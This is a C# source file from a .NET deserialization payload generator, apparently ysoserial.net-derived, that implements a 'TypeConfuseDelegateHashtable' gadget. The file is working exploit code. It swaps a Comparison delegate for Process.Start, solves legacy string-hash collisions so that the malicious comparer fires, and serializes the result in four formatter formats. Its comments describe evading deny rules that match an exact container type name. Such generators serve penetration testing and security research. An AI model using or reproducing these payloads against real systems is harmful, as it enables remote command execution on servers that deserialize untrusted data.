using NDesk.Options;
using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Runtime.Serialization;
using System.Runtime.Serialization.Formatters.Soap;
using System.Text;
using System.Xml;
using ysonet.Helpers;

namespace ysonet.Generators
{
    /*
     * TypeConfuseDelegateHashtable is James Forshaw's delegate/type confusion with a
     * different trigger container:
     *
     *   Hashtable.OnDeserialization
     *     -> matching low-31-bit string hashes
     *     -> CompatibleComparer.Equals
     *     -> ComparisonComparer<string>.Compare
     *     -> confused Comparison<string>
     *     -> Process.Start(string, string)
     *
     * Hashtable's legacy Comparer serialization member accepts the non-generic IComparer
     * implemented by ComparisonComparer<string>. Its HashCodeProvider is null, so the
     * internal CompatibleComparer adapter uses String.GetHashCode and calls Compare only
     * when the two keys have the same low 31 hash bits.
     *
     * The default payload contains an x86 table and an x64 table. Each uses a deterministic
     * shell-comment suffix that collides only under its target's legacy Framework string
     * hash. Both tables keep the exact two-argument Process.Start delegate, so the inactive
     * table is inert and the graph makes no calling-convention assumption. --exactargv
     * instead puts collision material after U+0000. Windows truncates there before
     * process creation, but the serviced x64 hash also stops there, so this mode is x86-only.
     *
     * A real Hashtable is not the authoring root: its writer copies keys from bucket order.
     * HashtableMarshal writes the legacy record with an explicit Keys array so the stored
     * executable is compared with the newly inserted argument string in that order.
     */
    public sealed class TypeConfuseDelegateHashtableGenerator : GenericGenerator
    {
        internal const string ExactArgvOptionName = "exactargv";
        // Keep the command separator adjacent to REM. XmlMinifier deliberately compacts
        // "&amp; " to "&amp;" inside text nodes; spelling the inert comment as " &rem "
        // makes the raw and minified argument strings identical, so the precomputed hash
        // collision survives both SOAP and NetDataContractSerializer minification.
        internal const string ShellCommentPrefix = " &rem ";

        // The alphabet is deliberately plain and stable. Four characters feed each of the
        // hash's two independent chains. 24^4 states per side give about 51 expected matches
        // for a 31-bit target while keeping the bounded table small enough for normal use.
        internal const string SolverAlphabet = "ABCDEFGHJKLMNPQRSTUVWXYZ";
        private const int FillerLength = 8;
        private const uint Low31Mask = 0x7fffffffU;
        private const int HashMultiplier = 1566083941;
        private const int X64Seed = 5381;
        private const int X86Seed = (5381 << 16) + 5381;
        private const string SoapComparerAliasNamespace = "YsonetTcdHashtableSoapComparer";
        private const string SoapComparerAliasType = "YsonetTcdHashtableComparerAlias";

        private bool exactArgv;

        private static readonly Comparison<string> BenignComparison =
            new Comparison<string>(String.CompareOrdinal);

        public override bool SupportsLegacyFx()
        {
            return false;
        }

        public override GadgetFacetSet Facets()
        {
            return new GadgetFacetSet()
                .WithKinds(PayloadKind.CodeExecution)
                .WithRequirements(GadgetRequirement.BuiltIn, GadgetRequirement.NetFramework)
                .WithVersions(RuntimeVersion.NetFx481);
        }

        public override string Finders()
        {
            return "James Forshaw";
        }

        public override string Contributors()
        {
            return "Soroush Dalili";
        }

        public override string AdditionalInfo()
        {
            return "Uses Hashtable's legacy CompatibleComparer path and deterministic string-hash "
                + "collisions, with no Workflow or PowerShell dependency. The target must use "
                + "the default non-randomized .NET Framework string hash; local --test checks "
                + "this process only. The measured target is .NET Framework 4.8.1. The default "
                + "payload supports x86 and x64 and appends an inert cmd comment to the child "
                + "command line. --exactargv preserves the original child arguments but is "
                + "x86-only. This alternate Hashtable root defeats only a rule that rejects an "
                + "exact sorted-container wire name; it does not defeat an allowlist or a policy "
                + "that rejects the delegate records below it.";
        }

        public override List<string> Labels()
        {
            return new List<string> { GadgetTags.Independent };
        }

        public override OptionSet Options()
        {
            return new OptionSet
            {
                {
                    ExactArgvOptionName,
                    "Preserve the original child argument string by placing collision data "
                        + "after U+0000. This form is x86-only and is required with --rawcmd; "
                        + "without it, the default dual-architecture form appends an inert "
                        + "cmd comment.",
                    v => exactArgv = v != null
                }
            }
            .WithMetadata(ExactArgvOptionName,
                new OptionMetadata(defaultValue: "false"));
        }

        // BinaryFormatter and LosFormatter transport the exact graph, including the U+0000
        // used by --exactargv. The two XML formatters carry the default, visible-comment graph
        // only. Soap uses the direct alias document below because its stock writer rejects a
        // closed generic ComparisonComparer<string> before asking it for serialization data.
        public override List<string> SupportedFormatters()
        {
            return new List<string>
            {
                Formatters.BinaryFormatter,
                Formatters.SoapFormatter,
                Formatters.LosFormatter,
                Formatters.NetDataContractSerializer,
            };
        }

        public override object Generate(string formatter, InputArgs inputArgs)
        {
            if (inputArgs == null)
                throw new ArgumentNullException("inputArgs");
            if (!IsSupported(formatter))
                throw new NotSupportedException(formatter + " is not supported by "
                    + Name() + ".");
            if (exactArgv && (formatter.Equals(Formatters.NetDataContractSerializer,
                    StringComparison.OrdinalIgnoreCase)
                || formatter.Equals(Formatters.SoapFormatter,
                    StringComparison.OrdinalIgnoreCase)))
                throw new NotSupportedException(Name() + " --" + ExactArgvOptionName
                    + " uses U+0000, which an XML 1.0 document cannot carry. Use "
                    + "BinaryFormatter or LosFormatter, or drop --"
                    + ExactArgvOptionName + ".");
            if (inputArgs.IsRawCmd && !exactArgv)
                throw new NotSupportedException(Name() + " --rawcmd requires --"
                    + ExactArgvOptionName + ". The dual-architecture form appends a cmd "
                    + "comment, which is not safe for an arbitrary executable's arguments.");

            InputArgs targetArgs = inputArgs.DeepCopy();
            ReadCommandFromFile(targetArgs);

            string executable = targetArgs.CmdFileName;
            string arguments = targetArgs.HasArguments ? targetArgs.CmdArguments : "";
            if (String.Equals(executable, arguments, StringComparison.Ordinal))
                throw new ArgumentException(Name() + " requires distinct executable and "
                    + "argument keys. Equal Hashtable keys collapse to one entry and never "
                    + "invoke the comparer during deserialization.");

            HashtableBranch[] branches = exactArgv
                ? BuildExactArgvBranches(executable, arguments)
                : BuildDualArchitectureBranches(executable, arguments);
            ValidateBranchMatrix(branches, exactArgv);

            if (inputArgs.Test)
                RequireSafeLocalHashBehavior(branches, exactArgv);

            if (formatter.Equals(Formatters.SoapFormatter,
                StringComparison.OrdinalIgnoreCase))
                return SerializeSoapBranches(branches, targetArgs);

            object[] graph = new object[branches.Length];
            for (int i = 0; i < branches.Length; i++)
                graph[i] = BuildHashtableMarshal(branches[i]);

            if (arguments.IndexOf('\0') >= 0)
                Debugging.ShowNote(targetArgs, Name() + ": the operator-supplied argument "
                    + "contains U+0000; Windows process creation uses only the prefix before "
                    + "the first null character.");
            Debugging.ShowNote(targetArgs, Name() + ": local hash behavior cannot establish "
                + "a remote target's architecture or randomized-hashing configuration.");

            return Serialize(graph, formatter, targetArgs);
        }

        private static object BuildHashtableMarshal(HashtableBranch branch)
        {
            Comparison<string> comparison = (Comparison<string>)MulticastDelegate.Combine(
                BenignComparison, BenignComparison);
            IComparer comparer = (IComparer)Comparer<string>.Create(comparison);

            Delegate attacker = new Func<string, string, Process>(Process.Start);
            FieldInfo invocationList = typeof(MulticastDelegate).GetField(
                "_invocationList", BindingFlags.Instance | BindingFlags.NonPublic);
            if (invocationList == null)
                throw new PlatformNotSupportedException(
                    "MulticastDelegate._invocationList is unavailable on this runtime.");
            object[] slots = comparison.GetInvocationList();
            slots[1] = attacker;
            invocationList.SetValue(comparison, slots);

            return new HashtableMarshal(comparer,
                new object[] { branch.Executable, branch.Arguments });
        }

        // SoapFormatter refuses the real closed generic comparer at authoring time. The
        // proxy writes the same one-member serialization shape under a temporary XML alias;
        // after SoapFormatter has produced a complete document, the shared XML mechanic
        // replaces only that element identity with ComparisonComparer<string>. The finished
        // payload contains no proxy or ysonet type.
        private object SerializeSoapBranches(HashtableBranch[] branches, InputArgs inputArgs)
        {
            object[] graph = new object[branches.Length];
            // One shared comparer gives the document one alias element and ordinary href
            // references from both Hashtables, matching the shared delegate semantics.
            var comparer = new SoapComparisonComparerProxy(
                BenignComparison,
                new Func<string, string, Process>(Process.Start));
            for (int i = 0; i < branches.Length; i++)
            {
                graph[i] = new HashtableMarshal(comparer,
                    new object[] { branches[i].Executable, branches[i].Arguments });
            }

            string payload;
            using (MemoryStream stream = new MemoryStream())
            {
                new SoapFormatter().Serialize(stream, graph);
                payload = Encoding.UTF8.GetString(stream.ToArray());
            }

            XmlDocument document = new XmlDocument();
            document.PreserveWhitespace = true;
            document.LoadXml(payload);
            Type comparisonComparer = RequireSoapType(typeof(Comparer<>).Assembly,
                "System.Collections.Generic.ComparisonComparer`1").MakeGenericType(
                    typeof(string));
            RewriteSoapTypeAlias(document,
                SoapComparerAliasNamespace, SoapComparerAliasType,
                comparisonComparer.FullName, comparisonComparer.Assembly.FullName);
            payload = document.OuterXml;

            if (inputArgs.Minify)
                payload = XmlMinifier.Minify(payload, null, null,
                    FormatterType.SoapFormatter, true);

            return FinishHandWrittenPayload(payload, Formatters.SoapFormatter,
                inputArgs, null, true);
        }

        private static Type RequireSoapType(Assembly assembly, string fullName)
        {
            Type type = assembly.GetType(fullName, false);
            if (type == null)
                throw new SerializationException("Required SOAP target type is unavailable: "
                    + fullName + " in " + assembly.FullName);
            return type;
        }

        private static void SetSoapAlias(SerializationInfo info,
            string aliasNamespace, string aliasType)
        {
            info.FullTypeName = aliasNamespace + "." + aliasType;
            info.AssemblyName = aliasNamespace;
        }

        private static HashtableBranch[] BuildDualArchitectureBranches(
            string executable, string arguments)
        {
            if (arguments.IndexOf('\0') >= 0)
            {
                // The x64 legacy hash stops at the first null, so no suffix can move it.
                // A natural collision can still use the exact two-argument x86 table on both
                // architectures; otherwise a dual-architecture graph cannot be constructed.
                HashtableBranch[] exact = BuildExactArgvBranches(executable, arguments);
                if (LegacyHashX64(executable) == LegacyHashX64(arguments))
                    return exact;
                throw new ArgumentException("The default dual-architecture form cannot solve "
                    + "an argument string containing U+0000 because the x64 Framework hash "
                    + "stops before the controllable suffix. Re-run with --"
                    + ExactArgvOptionName + " for the x86 exact-argument form.");
            }

            string baseArguments = arguments + ShellCommentPrefix;
            string x86Suffix = SolveSuffix(baseArguments, executable, HashModel.X86,
                HashModel.X64);
            string x64Suffix = SolveSuffix(baseArguments, executable, HashModel.X64,
                HashModel.X86);

            return new[]
            {
                new HashtableBranch("x86", executable, baseArguments + x86Suffix),
                new HashtableBranch("x64", executable, baseArguments + x64Suffix),
            };
        }

        private static HashtableBranch[] BuildExactArgvBranches(
            string executable, string arguments)
        {
            string suffix = SolveSuffix(arguments + "\0", executable,
                HashModel.X86, null);
            return new[]
            {
                new HashtableBranch("x86-exact", executable,
                    arguments + "\0" + suffix),
            };
        }

        private static void ValidateBranchMatrix(HashtableBranch[] branches, bool exact)
        {
            if (branches == null || branches.Length == 0)
                throw new InvalidOperationException("No Hashtable branch was built.");

            int x86Collisions = 0;
            int x64Collisions = 0;
            for (int i = 0; i < branches.Length; i++)
            {
                HashtableBranch branch = branches[i];
                if (String.Equals(branch.Executable, branch.Arguments,
                    StringComparison.Ordinal))
                    throw new InvalidOperationException("A solved Hashtable branch contains "
                        + "duplicate keys and would skip comparer invocation.");
                if (LegacyHashX86(branch.Executable) == LegacyHashX86(branch.Arguments))
                    x86Collisions++;
                if (LegacyHashX64(branch.Executable) == LegacyHashX64(branch.Arguments))
                    x64Collisions++;
            }

            if (x86Collisions != 1)
                throw new InvalidOperationException("The solved Hashtable graph has "
                    + x86Collisions + " x86 trigger branches; expected exactly one.");
            if (!exact && branches.Length == 2 && x64Collisions != 1)
                throw new InvalidOperationException("The solved Hashtable graph has "
                    + x64Collisions + " x64 trigger branches; expected exactly one.");
            if (!exact && branches.Length == 1 && x64Collisions != 1)
                throw new InvalidOperationException("The natural-collision Hashtable graph "
                    + "must trigger exactly once on x64.");
            if (exact && x64Collisions > 1)
                throw new InvalidOperationException("The exact-argument Hashtable graph has "
                    + "more than one x64 trigger branch.");
        }

        private static void RequireSafeLocalHashBehavior(
            HashtableBranch[] branches, bool exact)
        {
            int actualCollisions = 0;
            int modeledCollisions = 0;
            bool currentIsX64 = IntPtr.Size == 8;
            for (int i = 0; i < branches.Length; i++)
            {
                HashtableBranch branch = branches[i];
                if ((branch.Executable.GetHashCode() & 0x7fffffff)
                    == (branch.Arguments.GetHashCode() & 0x7fffffff))
                    actualCollisions++;
                int expectedExecutable = currentIsX64
                    ? LegacyHashX64(branch.Executable) : LegacyHashX86(branch.Executable);
                int expectedArguments = currentIsX64
                    ? LegacyHashX64(branch.Arguments) : LegacyHashX86(branch.Arguments);
                if (expectedExecutable == expectedArguments)
                    modeledCollisions++;

                if ((branch.Executable.GetHashCode() & 0x7fffffff) != expectedExecutable
                    || (branch.Arguments.GetHashCode() & 0x7fffffff) != expectedArguments)
                    throw new NotSupportedException("Local --test refused before "
                        + "deserialization because this process's String.GetHashCode does not "
                        + "match the stock " + (currentIsX64 ? "x64" : "x86")
                        + " .NET Framework model. Randomized string hashing or a different "
                        + "runtime implementation is effective.");
            }

            if (actualCollisions != 1 || modeledCollisions != 1)
                throw new NotSupportedException("Local --test refused before deserialization: "
                    + "the finished payload selects " + actualCollisions + " branches in this "
                    + (currentIsX64 ? "x64" : "x86") + " process (expected exactly one)."
                    + (exact && currentIsX64
                        ? " --exactargv is x86-only unless the original strings naturally "
                            + "collide under the x64 hash."
                        : ""));
        }

        // Both legacy Framework hashes maintain two independent chains and combine them as
        // h1 + h2 * 1566083941. The eight-character filler gives four characters to each
        // chain. Enumerating 24^4 states for h2 and looking up the required h1 contribution
        // is deterministic and bounded; it replaces an unbounded 2^31 brute-force search.
        private static string SolveSuffix(string prefix, string target,
            HashModel targetModel, HashModel? wrongModel)
        {
            HashPlans plans = BuildHashPlans(prefix, targetModel);
            uint targetHash = (uint)Hash(targetModel, target);
            int combinations = Pow(SolverAlphabet.Length, 4);
            Dictionary<uint, int> secondStates = new Dictionary<uint, int>(combinations);

            for (int code = 0; code < combinations; code++)
            {
                int h2 = plans.Second.Evaluate(code, targetModel);
                uint contribution = unchecked((uint)(h2 * HashMultiplier)) & Low31Mask;
                if (!secondStates.ContainsKey(contribution))
                    secondStates.Add(contribution, code);
            }

            for (int firstCode = 0; firstCode < combinations; firstCode++)
            {
                int h1 = plans.First.Evaluate(firstCode, targetModel);
                uint needed = unchecked(targetHash - ((uint)h1 & Low31Mask)) & Low31Mask;
                int secondCode;
                if (!secondStates.TryGetValue(needed, out secondCode))
                    continue;

                string suffix = plans.Combine(firstCode, secondCode);
                string candidate = prefix + suffix;
                if (Hash(targetModel, candidate) != (int)targetHash)
                    throw new InvalidOperationException("The bounded collision solver produced "
                        + "a suffix that failed its own " + targetModel + " verification.");
                if (wrongModel.HasValue
                    && Hash(wrongModel.Value, candidate) == Hash(wrongModel.Value, target))
                    continue;
                return suffix;
            }

            throw new InvalidOperationException("No deterministic " + targetModel
                + " low-31-bit string-hash collision was found within the bounded "
                + FillerLength + "-character " + SolverAlphabet.Length
                + "-symbol search. Change the command text and retry.");
        }

        internal static int LegacyHashX86(string value)
        {
            if (value == null) throw new ArgumentNullException("value");
            int hash1 = X86Seed;
            int hash2 = hash1;
            int remaining = value.Length;
            int position = 0;
            while (remaining > 2)
            {
                hash1 = StepX86(hash1, WordAt(value, position));
                hash2 = StepX86(hash2, WordAt(value, position + 2));
                position += 4;
                remaining -= 4;
            }
            if (remaining > 0)
                hash1 = StepX86(hash1, WordAt(value, position));
            return Low31(Combine(hash1, hash2));
        }

        internal static int LegacyHashX64(string value)
        {
            if (value == null) throw new ArgumentNullException("value");
            int hash1 = X64Seed;
            int hash2 = hash1;
            for (int i = 0; i < value.Length; i += 2)
            {
                int first = value[i];
                if (first == 0) break;
                hash1 = StepX64(hash1, first);
                if (i + 1 >= value.Length) break;
                int second = value[i + 1];
                if (second == 0) break;
                hash2 = StepX64(hash2, second);
            }
            return Low31(Combine(hash1, hash2));
        }

        private static int Hash(HashModel model, string value)
        {
            return model == HashModel.X86 ? LegacyHashX86(value) : LegacyHashX64(value);
        }

        private static int Combine(int hash1, int hash2)
        {
            return unchecked(hash1 + hash2 * HashMultiplier);
        }

        private static int Low31(int value)
        {
            return (int)((uint)value & Low31Mask);
        }

        private static int StepX86(int hash, int word)
        {
            return unchecked(((hash << 5) + hash + (hash >> 27)) ^ word);
        }

        private static int StepX64(int hash, int character)
        {
            return unchecked(((hash << 5) + hash) ^ character);
        }

        private static int WordAt(string value, int position)
        {
            int low = position < value.Length ? value[position] : 0;
            int high = position + 1 < value.Length ? value[position + 1] : 0;
            return low | (high << 16);
        }

        private static HashPlans BuildHashPlans(string prefix, HashModel model)
        {
            return model == HashModel.X86
                ? BuildX86Plans(prefix) : BuildX64Plans(prefix);
        }

        private static HashPlans BuildX64Plans(string prefix)
        {
            if (prefix.IndexOf('\0') >= 0)
                throw new InvalidOperationException("The x64 collision solver cannot move a "
                    + "hash after U+0000 because the target hash stops there.");

            ChainPlan first = new ChainPlan(X64Seed);
            ChainPlan second = new ChainPlan(X64Seed);
            for (int position = 0; position < prefix.Length + FillerLength; position++)
            {
                ChainPlan chain = (position & 1) == 0 ? first : second;
                if (position < prefix.Length)
                    chain.FoldFixed(prefix[position], HashModel.X64);
                else
                    chain.AddVariable(position - prefix.Length, false);
            }
            first.AssignLocalVariables();
            second.AssignLocalVariables();
            return new HashPlans(first, second);
        }

        private static HashPlans BuildX86Plans(string prefix)
        {
            ChainPlan first = new ChainPlan(X86Seed);
            ChainPlan second = new ChainPlan(X86Seed);
            int totalLength = prefix.Length + FillerLength;
            int wordIndex = 0;
            for (int position = 0; position < totalLength; position += 2, wordIndex++)
            {
                ChainPlan chain = (wordIndex & 1) == 0 ? first : second;
                HashTerm term = new HashTerm();
                AddX86Character(term, prefix, position, false);
                AddX86Character(term, prefix, position + 1, true);
                if (term.HasVariable)
                    chain.Terms.Add(term);
                else
                    chain.FoldFixed(term.FixedValue, HashModel.X86);
            }
            first.AssignLocalVariables();
            second.AssignLocalVariables();
            return new HashPlans(first, second);
        }

        private static void AddX86Character(HashTerm term, string prefix,
            int absolutePosition, bool high)
        {
            if (absolutePosition < prefix.Length)
            {
                if (high) term.FixedValue |= prefix[absolutePosition] << 16;
                else term.FixedValue |= prefix[absolutePosition];
                return;
            }
            if (absolutePosition >= prefix.Length + FillerLength)
                return;

            int globalVariable = absolutePosition - prefix.Length;
            if (high) term.HighGlobalVariable = globalVariable;
            else term.LowGlobalVariable = globalVariable;
            term.HasVariable = true;
        }

        private static int Pow(int value, int exponent)
        {
            int result = 1;
            for (int i = 0; i < exponent; i++)
                result = checked(result * value);
            return result;
        }

        private static void ReadCommandFromFile(InputArgs inputArgs)
        {
            if (!string.IsNullOrEmpty(inputArgs.CmdFromFile))
                inputArgs.Cmd = inputArgs.CmdFromFile;
        }

        private enum HashModel
        {
            X86,
            X64,
        }

        internal sealed class HashtableBranch
        {
            internal readonly string Architecture;
            internal readonly string Executable;
            internal readonly string Arguments;

            internal HashtableBranch(string architecture, string executable,
                string arguments)
            {
                Architecture = architecture;
                Executable = executable;
                Arguments = arguments;
            }
        }

        private sealed class HashPlans
        {
            internal readonly ChainPlan First;
            internal readonly ChainPlan Second;

            internal HashPlans(ChainPlan first, ChainPlan second)
            {
                First = first;
                Second = second;
            }

            internal string Combine(int firstCode, int secondCode)
            {
                char[] filler = new char[FillerLength];
                First.WriteCandidate(firstCode, filler);
                Second.WriteCandidate(secondCode, filler);
                return new string(filler);
            }
        }

        private sealed class ChainPlan
        {
            internal int InitialHash;
            internal readonly List<HashTerm> Terms = new List<HashTerm>();
            internal readonly List<int> GlobalVariables = new List<int>();

            internal ChainPlan(int initialHash)
            {
                InitialHash = initialHash;
            }

            internal void FoldFixed(int value, HashModel model)
            {
                InitialHash = model == HashModel.X86
                    ? StepX86(InitialHash, value) : StepX64(InitialHash, value);
            }

            internal void AddVariable(int globalVariable, bool high)
            {
                HashTerm term = new HashTerm();
                term.HasVariable = true;
                if (high) term.HighGlobalVariable = globalVariable;
                else term.LowGlobalVariable = globalVariable;
                Terms.Add(term);
            }

            internal void AssignLocalVariables()
            {
                for (int i = 0; i < Terms.Count; i++)
                {
                    HashTerm term = Terms[i];
                    if (term.LowGlobalVariable >= 0)
                        term.LowLocalVariable = LocalIndex(term.LowGlobalVariable);
                    if (term.HighGlobalVariable >= 0)
                        term.HighLocalVariable = LocalIndex(term.HighGlobalVariable);
                }
                if (GlobalVariables.Count != 4)
                    throw new InvalidOperationException("Each legacy hash chain must receive "
                        + "exactly four controllable filler characters (got "
                        + GlobalVariables.Count + ").");
            }

            private int LocalIndex(int globalVariable)
            {
                int found = GlobalVariables.IndexOf(globalVariable);
                if (found >= 0) return found;
                GlobalVariables.Add(globalVariable);
                return GlobalVariables.Count - 1;
            }

            internal int Evaluate(int code, HashModel model)
            {
                int radix = SolverAlphabet.Length;
                int c0 = SolverAlphabet[code % radix]; code /= radix;
                int c1 = SolverAlphabet[code % radix]; code /= radix;
                int c2 = SolverAlphabet[code % radix]; code /= radix;
                int c3 = SolverAlphabet[code % radix];
                int hash = InitialHash;
                for (int i = 0; i < Terms.Count; i++)
                {
                    HashTerm term = Terms[i];
                    int value = term.FixedValue;
                    if (term.LowLocalVariable >= 0)
                        value |= Candidate(term.LowLocalVariable, c0, c1, c2, c3);
                    if (term.HighLocalVariable >= 0)
                        value |= Candidate(term.HighLocalVariable, c0, c1, c2, c3) << 16;
                    hash = model == HashModel.X86
                        ? StepX86(hash, value) : StepX64(hash, value);
                }
                return hash;
            }

            internal void WriteCandidate(int code, char[] filler)
            {
                int radix = SolverAlphabet.Length;
                for (int i = 0; i < 4; i++)
                {
                    filler[GlobalVariables[i]] = SolverAlphabet[code % radix];
                    code /= radix;
                }
            }

            private static int Candidate(int index, int c0, int c1, int c2, int c3)
            {
                if (index == 0) return c0;
                if (index == 1) return c1;
                if (index == 2) return c2;
                return c3;
            }
        }

        private sealed class HashTerm
        {
            internal int FixedValue;
            internal bool HasVariable;
            internal int LowGlobalVariable = -1;
            internal int HighGlobalVariable = -1;
            internal int LowLocalVariable = -1;
            internal int HighLocalVariable = -1;
        }

        [Serializable]
        private sealed class SoapComparisonComparerProxy : IComparer, ISerializable
        {
            private readonly Comparison<string> authoringComparison;
            private readonly SoapDelegateProxy comparison;

            internal SoapComparisonComparerProxy(Comparison<string> benignComparison,
                Delegate attacker)
            {
                authoringComparison = benignComparison;
                comparison = new SoapDelegateProxy(benignComparison, attacker);
            }

            private SoapComparisonComparerProxy(SerializationInfo info,
                StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only SOAP comparer proxy is never deserialized.");
            }

            public int Compare(object left, object right)
            {
                return authoringComparison((string)left, (string)right);
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                SetSoapAlias(info, SoapComparerAliasNamespace, SoapComparerAliasType);
                info.AddValue("_comparison", comparison, typeof(object));
            }
        }

        [Serializable]
        private sealed class SoapDelegateEntryProxy : ISerializable
        {
            private readonly string delegateType;
            private readonly string delegateAssembly;
            private readonly string targetAssembly;
            private readonly string targetType;
            private readonly string method;
            private readonly SoapDelegateEntryProxy next;

            internal SoapDelegateEntryProxy(string delegateType, string delegateAssembly,
                string targetAssembly, string targetType, string method,
                SoapDelegateEntryProxy next)
            {
                this.delegateType = delegateType;
                this.delegateAssembly = delegateAssembly;
                this.targetAssembly = targetAssembly;
                this.targetType = targetType;
                this.method = method;
                this.next = next;
            }

            private SoapDelegateEntryProxy(SerializationInfo info,
                StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only SOAP delegate-entry proxy is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.SetType(RequireSoapType(typeof(object).Assembly,
                    "System.DelegateSerializationHolder+DelegateEntry"));
                info.AddValue("type", delegateType);
                info.AddValue("assembly", delegateAssembly);
                info.AddValue("target", null);
                info.AddValue("targetTypeAssembly", targetAssembly);
                info.AddValue("targetTypeName", targetType);
                info.AddValue("methodName", method);
                info.AddValue("delegateEntry", next);
            }
        }

        [Serializable]
        private sealed class SoapDelegateProxy : ISerializable
        {
            private readonly SoapDelegateEntryProxy entry;
            private readonly MethodInfo attackerMethod;
            private readonly MethodInfo benignMethod;

            internal SoapDelegateProxy(Comparison<string> benignComparison,
                Delegate attacker)
            {
                if (benignComparison == null)
                    throw new ArgumentNullException("benignComparison");
                if (attacker == null)
                    throw new ArgumentNullException("attacker");
                if (benignComparison.Target != null || attacker.Target != null)
                    throw new ArgumentException("The direct Hashtable SOAP form requires "
                        + "static methods in both invocation-list slots.");

                benignMethod = benignComparison.Method;
                attackerMethod = attacker.Method;
                SoapDelegateEntryProxy benign = new SoapDelegateEntryProxy(
                    benignComparison.GetType().FullName,
                    benignComparison.GetType().Assembly.FullName,
                    benignMethod.DeclaringType.Assembly.FullName,
                    benignMethod.DeclaringType.FullName,
                    benignMethod.Name,
                    null);

                // DelegateSerializationHolder stores this linked list in reverse physical
                // order. Reconstruction restores benign comparison -> Process.Start.
                entry = new SoapDelegateEntryProxy(
                    attacker.GetType().FullName,
                    attacker.GetType().Assembly.FullName,
                    attackerMethod.DeclaringType.Assembly.FullName,
                    attackerMethod.DeclaringType.FullName,
                    attackerMethod.Name,
                    benign);
            }

            private SoapDelegateProxy(SerializationInfo info, StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only SOAP delegate proxy is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.SetType(RequireSoapType(typeof(object).Assembly,
                    "System.DelegateSerializationHolder"));
                info.AddValue("Delegate", entry);
                info.AddValue("method0", attackerMethod);
                info.AddValue("method1", benignMethod);
            }
        }

        [Serializable]
        private sealed class HashtableMarshal : ISerializable
        {
            private readonly IComparer comparer;
            private readonly object[] keys;

            internal HashtableMarshal(IComparer comparer, object[] keys)
            {
                this.comparer = comparer;
                this.keys = keys;
            }

            private HashtableMarshal(SerializationInfo info, StreamingContext context)
            {
                throw new NotSupportedException(
                    "The generation-only Hashtable marshal is never deserialized.");
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                info.SetType(typeof(Hashtable));
                info.AddValue("LoadFactor", 0.72f);
                info.AddValue("Version", 2);
                info.AddValue("Comparer", comparer, typeof(IComparer));
                info.AddValue("HashCodeProvider", null, typeof(IHashCodeProvider));
                info.AddValue("HashSize", 3);
                info.AddValue("Keys", keys, typeof(object[]));
                info.AddValue("Values", new object[] { null, null }, typeof(object[]));
                // A real legacy-comparer record omits KeyComparer. Writing null is accepted
                // by Hashtable's reader and makes the load-bearing choice explicit: the null
                // key comparer lets Comparer/HashCodeProvider construct CompatibleComparer.
                info.AddValue("KeyComparer", null, typeof(IEqualityComparer));
            }
        }
    }
}
